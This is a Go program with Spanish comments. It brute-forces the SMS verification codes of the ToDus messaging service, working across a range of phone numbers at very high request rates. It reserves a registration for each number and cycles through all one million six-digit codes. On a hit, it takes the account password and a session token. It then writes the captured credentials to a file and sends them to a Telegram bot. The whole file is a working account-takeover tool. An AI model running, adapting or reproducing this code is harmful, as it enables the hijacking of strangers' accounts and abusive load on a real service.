package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"os"
	"os/signal"
	"regexp"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

var (
	flagStart    = flag.Int64("start", 5350321301, "phone start")
	flagEnd      = flag.Int64("end", 5350321399, "phone end (inclusive)")
	flagRate     = flag.Int("rate", 500000, "requests per second")
	flagParallel = flag.Int("parallel", 100, "phones in parallel")
	flagWorkers  = flag.Int("workers", 10, "OTP workers per phone")
	flagOTPMax   = flag.Int("otp-max", 1_000_000, "OTP space size")
	flagCTTTL    = flag.Duration("ct-ttl", 300*time.Second, "ct TTL (0 = no expiry)")
	flagResults  = flag.String("results", "resultados.ndjson", "results file")
	flagState    = flag.String("state", "estado.json", "state file")
	flagAuth     = flag.String("auth", "https://auth.todus.cu", "auth base URL")
	flagTimeout  = flag.Int("timeout-secs", 5, "HTTP timeout per request")
	flagMaxRetry = flag.Int("max-retries", 2, "max retries per code")
	flagTGToken  = flag.String("tg-token", "", "Telegram bot token")
	flagTGChatID = flag.String("tg-chat-id", "", "Telegram chat ID")
)

const (
	version = "21846"
	ua      = "ToDus 2.1.1 Auth"
)

// ===================== PROTOBUF =====================

func encVarint(n uint64) []byte {
	var out [10]byte
	i := 0
	for {
		b := byte(n & 0x7F)
		n >>= 7
		if n != 0 {
			out[i] = b | 0x80
		} else {
			out[i] = b
			return out[:i+1]
		}
		i++
	}
}

func encStr(field int, s string) []byte {
	hdr := encVarint(uint64(field<<3 | 2))
	ln := encVarint(uint64(len(s)))
	out := make([]byte, 0, len(hdr)+len(ln)+len(s))
	out = append(out, hdr...)
	out = append(out, ln...)
	out = append(out, s...)
	return out
}

// ===================== TOKEN 150 BYTES =====================

const tokenChars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

func generateToken(n int) string {
	b := make([]byte, n)
	for i := range b {
		idx, _ := rand.Int(rand.Reader, big.NewInt(int64(len(tokenChars))))
		b[i] = tokenChars[idx.Int64()]
	}
	return string(b)
}

// ===================== HTTP =====================

func buildClient(conns int) *http.Client {
	tr := &http.Transport{
		MaxIdleConns:        conns * 2,
		MaxIdleConnsPerHost: conns * 2,
		MaxConnsPerHost:     conns * 2,
		DisableCompression:  true,
		DialContext: (&net.Dialer{
			Timeout:   5 * time.Second,
			KeepAlive: 60 * time.Second,
		}).DialContext,
		IdleConnTimeout: 90 * time.Second,
		WriteBufferSize: 4 * 1024,
		ReadBufferSize:  4 * 1024,
	}
	return &http.Client{Transport: tr, Timeout: time.Duration(*flagTimeout) * time.Second}
}

func setHeaders(req *http.Request) {
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("Origin", "https://web.todus.cu")
	req.Header.Set("Referer", "https://web.todus.cu")
	req.Header.Set("User-Agent", ua)
}

// ===================== OUTCOMES =====================

type outcome int

const (
	outInvalid outcome = iota
	outTransient
	outFound
)

type OTPResult struct {
	Phone   string `json:"phone"`
	Code    string `json:"code"`
	Passwd  string `json:"passwd"`
	Alias   string `json:"alias,omitempty"`
	ToDusID string `json:"toDusId,omitempty"`
}

// ===================== EXTRACT PASSWD =====================

var reHex96 = regexp.MustCompile(`[a-f0-9]{96}`)
var reJWT = regexp.MustCompile(`eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+`)

// extractPasswd extrae el passwd de la respuesta del register.
// ToDus real devuelve texto plano con el passwd de 96 chars.
// El mock puede devolver JSON o protobuf.
func extractPasswd(raw []byte) string {
	// 1) JSON: {"passwd":"..."} o {"password":"..."}
	var j map[string]any
	if json.Unmarshal(raw, &j) == nil {
		for _, k := range []string{"passwd", "password", "token", "secret"} {
			if v, ok := j[k].(string); ok && len(v) >= 32 {
				return v
			}
		}
	}

	// 2) backtick: `passwd`
	if idx := bytes.Index(raw, []byte("`")); idx >= 0 && idx+1+96 <= len(raw) {
		return string(raw[idx+1 : idx+1+96])
	}

	// 3) JWT
	if m := reJWT.Find(raw); m != nil {
		return string(m)
	}

	// 4) hex 96 chars
	if m := reHex96.Find(raw); m != nil {
		return string(m)
	}

	// 5) texto plano: bytes 5-166 (como ToDus real)
	if len(raw) >= 166 {
		s := string(raw[5:166])
		if isPrintable(s) {
			return s
		}
	}

	// 6) si todo el body es imprimible y >= 32 chars, usarlo
	if len(raw) >= 32 && isPrintable(string(raw)) {
		return string(raw)
	}

	return ""
}

func isPrintable(s string) bool {
	for _, r := range s {
		if r < 0x20 || r > 0x7E {
			return false
		}
	}
	return true
}

// ===================== RESERVE =====================

func reserve(ctx context.Context, client *http.Client, phone, ct string) (int, []byte, error) {
	body := encStr(1, phone)
	body = append(body, encStr(2, ct)...)

	req, err := http.NewRequestWithContext(ctx, "POST",
		*flagAuth+"/v2/auth/users.reserve", bytes.NewReader(body))
	if err != nil {
		return 0, nil, err
	}
	setHeaders(req)

	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, raw, nil
}

// ===================== REGISTER =====================

func attemptRegister(ctx context.Context, client *http.Client,
	phone, ct string, code int) (outcome, *OTPResult, []byte, error) {

	body := encStr(1, phone)
	body = append(body, encStr(2, ct)...)
	codeStr := fmt.Sprintf("%06d", code)
	body = append(body, encStr(3, codeStr)...)

	req, err := http.NewRequestWithContext(ctx, "POST",
		*flagAuth+"/v2/auth/users.register", bytes.NewReader(body))
	if err != nil {
		return outTransient, nil, nil, err
	}
	setHeaders(req)

	resp, err := client.Do(req)
	if err != nil {
		return outTransient, nil, nil, err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(resp.Body)
	if err != nil {
		return outTransient, nil, nil, err
	}

	switch {
	case resp.StatusCode == 200:
		passwd := extractPasswd(raw)
		if passwd == "" {
			return outInvalid, nil, raw, nil
		}
		return outFound, &OTPResult{
			Phone:  phone,
			Code:   codeStr,
			Passwd: passwd,
		}, raw, nil

	case resp.StatusCode == 404:
		// 404 con JSON {"error":"sms-code-mismatch"} = código incorrecto
		// 404 con "404 page not found" = ruta no existe (transitorio)
		if bytes.Contains(raw, []byte("sms-code-mismatch")) ||
			bytes.Contains(raw, []byte("invalid-code")) ||
			bytes.Contains(raw, []byte("invalid-ct")) {
			return outInvalid, nil, raw, nil
		}
		return outTransient, nil, raw, fmt.Errorf("HTTP 404: %s", truncate(string(raw), 100))

	case resp.StatusCode == 400:
		// 400 con sms-code-mismatch = código incorrecto
		if bytes.Contains(raw, []byte("sms-code-mismatch")) ||
			bytes.Contains(raw, []byte("invalid-code")) {
			return outInvalid, nil, raw, nil
		}
		return outInvalid, nil, raw, nil

	case resp.StatusCode >= 500 || resp.StatusCode == 429 || resp.StatusCode == 408:
		return outTransient, nil, raw, fmt.Errorf("HTTP %d", resp.StatusCode)

	default:
		return outInvalid, nil, raw, nil
	}
}

// ===================== GET TOKEN (4 campos) =====================

func getToken(ctx context.Context, client *http.Client, phone, passwd string) (string, error) {
	body := encStr(1, phone)
	body = append(body, encStr(2, passwd)...)
	body = append(body, encStr(3, generateToken(150))...)
	body = append(body, encStr(4, version)...)

	req, err := http.NewRequestWithContext(ctx, "POST",
		*flagAuth+"/v2/auth/token", bytes.NewReader(body))
	if err != nil {
		return "", err
	}
	setHeaders(req)

	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != 200 {
		return "", fmt.Errorf("token HTTP %d: %s", resp.StatusCode, truncate(string(raw), 120))
	}
	if m := reJWT.Find(raw); m != nil {
		return string(m), nil
	}
	return strings.TrimSpace(string(raw)), nil
}

// ===================== RATE LIMITER =====================

type tokenBucket struct {
	ch           chan struct{}
	burstPerTick int
	stopCh       chan struct{}
	wg           sync.WaitGroup
}

func newTokenBucket(rate int) *tokenBucket {
	burstPerTick := rate / 100
	if burstPerTick < 1 {
		burstPerTick = 1
	}
	bufSize := burstPerTick * 2
	return &tokenBucket{
		ch:           make(chan struct{}, bufSize),
		burstPerTick: burstPerTick,
		stopCh:       make(chan struct{}),
	}
}

func (tb *tokenBucket) Start() {
	tb.wg.Add(1)
	go func() {
		defer tb.wg.Done()
		ticker := time.NewTicker(10 * time.Millisecond)
		defer ticker.Stop()
		for {
			select {
			case <-tb.stopCh:
				return
			case <-ticker.C:
				for i := 0; i < tb.burstPerTick; i++ {
					select {
					case tb.ch <- struct{}{}:
					default:
					}
				}
			}
		}
	}()
}

func (tb *tokenBucket) Take(ctx context.Context) bool {
	select {
	case <-tb.ch:
		return true
	case <-ctx.Done():
		return false
	}
}

func (tb *tokenBucket) Stop() {
	close(tb.stopCh)
	tb.wg.Wait()
}

// ===================== TELEGRAM =====================

type telegramBot struct {
	token  string
	chatID string
	client *http.Client
}

func newTelegramBot(token, chatID string) *telegramBot {
	if token == "" || chatID == "" {
		return nil
	}
	return &telegramBot{
		token:  token,
		chatID: chatID,
		client: &http.Client{Timeout: 10 * time.Second},
	}
}

func (tb *telegramBot) notify(text string) {
	if tb == nil {
		return
	}
	payload := map[string]any{
		"chat_id":                  tb.chatID,
		"text":                     text,
		"parse_mode":               "HTML",
		"disable_web_page_preview": true,
	}
	b, _ := json.Marshal(payload)
	url := fmt.Sprintf("https://api.telegram.org/bot%s/sendMessage", tb.token)
	resp, err := tb.client.Post(url, "application/json", bytes.NewReader(b))
	if err != nil {
		return
	}
	defer resp.Body.Close()
}

func formatMessage(r *OTPResult, raw []byte) string {
	hex := hexEncode(raw)
	return fmt.Sprintf(
		"<b>✓ Registro exitoso</b>\n"+
			"<b>Número:</b> <code>%s</code>\n"+
			"<b>OTP:</b> <code>%s</code>\n"+
			"<b>Passwd:</b> <code>%s</code>\n"+
			"<b>Respuesta cruda (hex):</b>\n<code>%s</code>",
		htmlEscape(r.Phone), htmlEscape(r.Code), htmlEscape(r.Passwd), htmlEscape(hex),
	)
}

func htmlEscape(s string) string {
	s = strings.ReplaceAll(s, "&", "&amp;")
	s = strings.ReplaceAll(s, "<", "&lt;")
	s = strings.ReplaceAll(s, ">", "&gt;")
	return s
}

func hexEncode(data []byte) string {
	const hex = "0123456789abcdef"
	out := make([]byte, len(data)*2)
	for i, b := range data {
		out[i*2] = hex[b>>4]
		out[i*2+1] = hex[b&0x0F]
	}
	return string(out)
}

// ===================== STATE =====================

type PhoneState struct {
	Phone    string    `json:"phone"`
	CT       string    `json:"ct"`
	CTTime   time.Time `json:"ct_time"`
	NextCode int       `json:"next_code"`
	Done     bool      `json:"done"`
	Found    bool      `json:"found"`
	Expired  bool      `json:"expired"`
}

type NDJSONWriter struct {
	mu  sync.Mutex
	f   *os.File
	enc *json.Encoder
}

func NewNDJSONWriter(path string) (*NDJSONWriter, error) {
	f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0600)
	if err != nil {
		return nil, err
	}
	return &NDJSONWriter{f: f, enc: json.NewEncoder(f)}, nil
}

func (w *NDJSONWriter) Write(v any) error {
	w.mu.Lock()
	defer w.mu.Unlock()
	return w.enc.Encode(v)
}

func (w *NDJSONWriter) Close() error { return w.f.Close() }

// ===================== PROCESS PHONE =====================

func processPhone(ctx context.Context, client *http.Client,
	phone string, st *PhoneState, writer *NDJSONWriter,
	tb *tokenBucket, tg *telegramBot, progress *atomic.Int64,
	foundTotal *atomic.Int64) {

	needReserve := st.CT == ""
	if !needReserve && *flagCTTTL > 0 && time.Since(st.CTTime) > *flagCTTTL {
		st.Expired = true
		needReserve = true
	}
	if needReserve {
		if !tb.Take(ctx) {
			return
		}
		ct := generateToken(150)
		code, raw, err := reserve(ctx, client, phone, ct)
		if err != nil || code != 200 {
			fmt.Printf("[!] reserve %s: code=%d err=%v body=%s\n",
				phone, code, err, truncate(string(raw), 120))
			st.Done = true
			return
		}
		st.CT = ct
		st.CTTime = time.Now()
		st.NextCode = 0
		st.Expired = false
	}

	var (
		next  atomic.Int64
		found atomic.Bool
		wg    sync.WaitGroup
	)
	next.Store(int64(st.NextCode))

	worker := func() {
		defer wg.Done()
		for {
			if found.Load() || ctx.Err() != nil {
				return
			}
			if *flagCTTTL > 0 && time.Since(st.CTTime) > *flagCTTTL {
				st.Expired = true
				return
			}
			if !tb.Take(ctx) {
				return
			}
			n := next.Add(1) - 1
			if n >= int64(*flagOTPMax) {
				return
			}
			code := int(n)
			progress.Add(1)

			oc, res, raw, _ := attemptRegister(ctx, client, phone, st.CT, code)

			switch oc {
			case outFound:
				found.Store(true)
				foundTotal.Add(1)
				fmt.Printf("\n[✓] %s → código %06d  passwd=%s\n",
					phone, code, res.Passwd)
				_ = writer.Write(res)
				if tg != nil {
					go tg.notify(formatMessage(res, raw))
				}
				return

			case outTransient:
				for attempt := 1; attempt < *flagMaxRetry && !found.Load() && ctx.Err() == nil; attempt++ {
					if !tb.Take(ctx) {
						return
					}
					oc2, res2, raw2, _ := attemptRegister(ctx, client, phone, st.CT, code)
					if oc2 == outFound {
						found.Store(true)
						foundTotal.Add(1)
						fmt.Printf("\n[✓] %s → código %06d (retry)  passwd=%s\n",
							phone, code, res2.Passwd)
						_ = writer.Write(res2)
						if tg != nil {
							go tg.notify(formatMessage(res2, raw2))
						}
						return
					}
					if oc2 == outInvalid {
						break
					}
				}

			case outInvalid:
			}
		}
	}

	wg.Add(*flagWorkers)
	for i := 0; i < *flagWorkers; i++ {
		go worker()
	}
	wg.Wait()

	st.NextCode = int(next.Load())
	if found.Load() {
		st.Done = true
		st.Found = true
	}
	if st.NextCode >= *flagOTPMax {
		st.Done = true
	}
}

// ===================== MAIN =====================

func main() {
	flag.Parse()
	runtime.GOMAXPROCS(runtime.NumCPU())

	ctx, cancel := signal.NotifyContext(context.Background(),
		syscall.SIGINT, syscall.SIGTERM)
	defer cancel()

	states := map[string]*PhoneState{}
	if b, err := os.ReadFile(*flagState); err == nil {
		var arr []*PhoneState
		if json.Unmarshal(b, &arr) == nil {
			for _, s := range arr {
				states[s.Phone] = s
			}
			fmt.Printf("[*] Estado cargado: %d números\n", len(arr))
		}
	}

	type job struct {
		phone string
		st    *PhoneState
	}
	var jobs []job
	for p := *flagStart; p <= *flagEnd; p++ {
		ph := fmt.Sprintf("%d", p)
		st, ok := states[ph]
		if !ok {
			st = &PhoneState{Phone: ph}
			states[ph] = st
		}
		if st.Done {
			continue
		}
		jobs = append(jobs, job{phone: ph, st: st})
	}

	total := len(jobs)
	fmt.Printf("[*] Rango: %d → %d\n", *flagStart, *flagEnd)
	fmt.Printf("[*] Pendientes: %d números\n", total)
	fmt.Printf("[*] Paralelismo: %d números × %d workers = %d gorutinas\n",
		*flagParallel, *flagWorkers, *flagParallel * *flagWorkers)
	fmt.Printf("[*] Rate total: %d req/s\n", *flagRate)
	fmt.Printf("[*] Auth: %s\n", *flagAuth)
	if total == 0 {
		fmt.Println("[*] Nada que hacer.")
		return
	}

	client := buildClient(*flagParallel * *flagWorkers)
	tg := newTelegramBot(*flagTGToken, *flagTGChatID)

	writer, err := NewNDJSONWriter(*flagResults)
	if err != nil {
		fmt.Printf("[!] no se pudo abrir %s: %v\n", *flagResults, err)
		os.Exit(1)
	}
	defer writer.Close()

	tb := newTokenBucket(*flagRate)
	tb.Start()
	defer tb.Stop()

	var (
		jobIdx     atomic.Int64
		progress   atomic.Int64
		foundTotal atomic.Int64
		wg         sync.WaitGroup
	)
	t0 := time.Now()

	phoneWorker := func() {
		defer wg.Done()
		for {
			if ctx.Err() != nil {
				return
			}
			i := jobIdx.Add(1) - 1
			if i >= int64(total) {
				return
			}
			j := jobs[i]
			processPhone(ctx, client, j.phone, j.st, writer, tb, tg, &progress, &foundTotal)
		}
	}

	wg.Add(*flagParallel)
	for i := 0; i < *flagParallel; i++ {
		go phoneWorker()
	}

	saveTicker := time.NewTicker(10 * time.Second)
	defer saveTicker.Stop()
	go func() {
		for {
			select {
			case <-ctx.Done():
				return
			case <-saveTicker.C:
				saveState(states)
			}
		}
	}()

	progTicker := time.NewTicker(5 * time.Second)
	defer progTicker.Stop()
	go func() {
		for {
			select {
			case <-ctx.Done():
				return
			case <-progTicker.C:
				pr := progress.Load()
				el := time.Since(t0).Seconds()
				rate := 0.0
				if el > 0 {
					rate = float64(pr) / el
				}
				fmt.Printf("[*] %5.1fs | OTP=%d | %.0f req/s | found=%d\n",
					el, pr, rate, foundTotal.Load())
			}
		}
	}()

	wg.Wait()
	saveState(states)

	el := time.Since(t0)
	fmt.Printf("\n[*] Terminado en %.1fs (%.1f min)\n", el.Seconds(), el.Minutes())
	fmt.Printf("[*] OTP probados: %d\n", progress.Load())
	fmt.Printf("[*] Encontrados: %d\n", foundTotal.Load())
}

func saveState(states map[string]*PhoneState) {
	arr := make([]*PhoneState, 0, len(states))
	for _, s := range states {
		arr = append(arr, s)
	}
	b, _ := json.MarshalIndent(arr, "", "  ")
	tmp := *flagState + ".tmp"
	if err := os.WriteFile(tmp, b, 0600); err == nil {
		_ = os.Rename(tmp, *flagState)
	}
}

func truncate(s string, n int) string {
	if len(s) > n {
		return s[:n] + "..."
	}
	return s
}
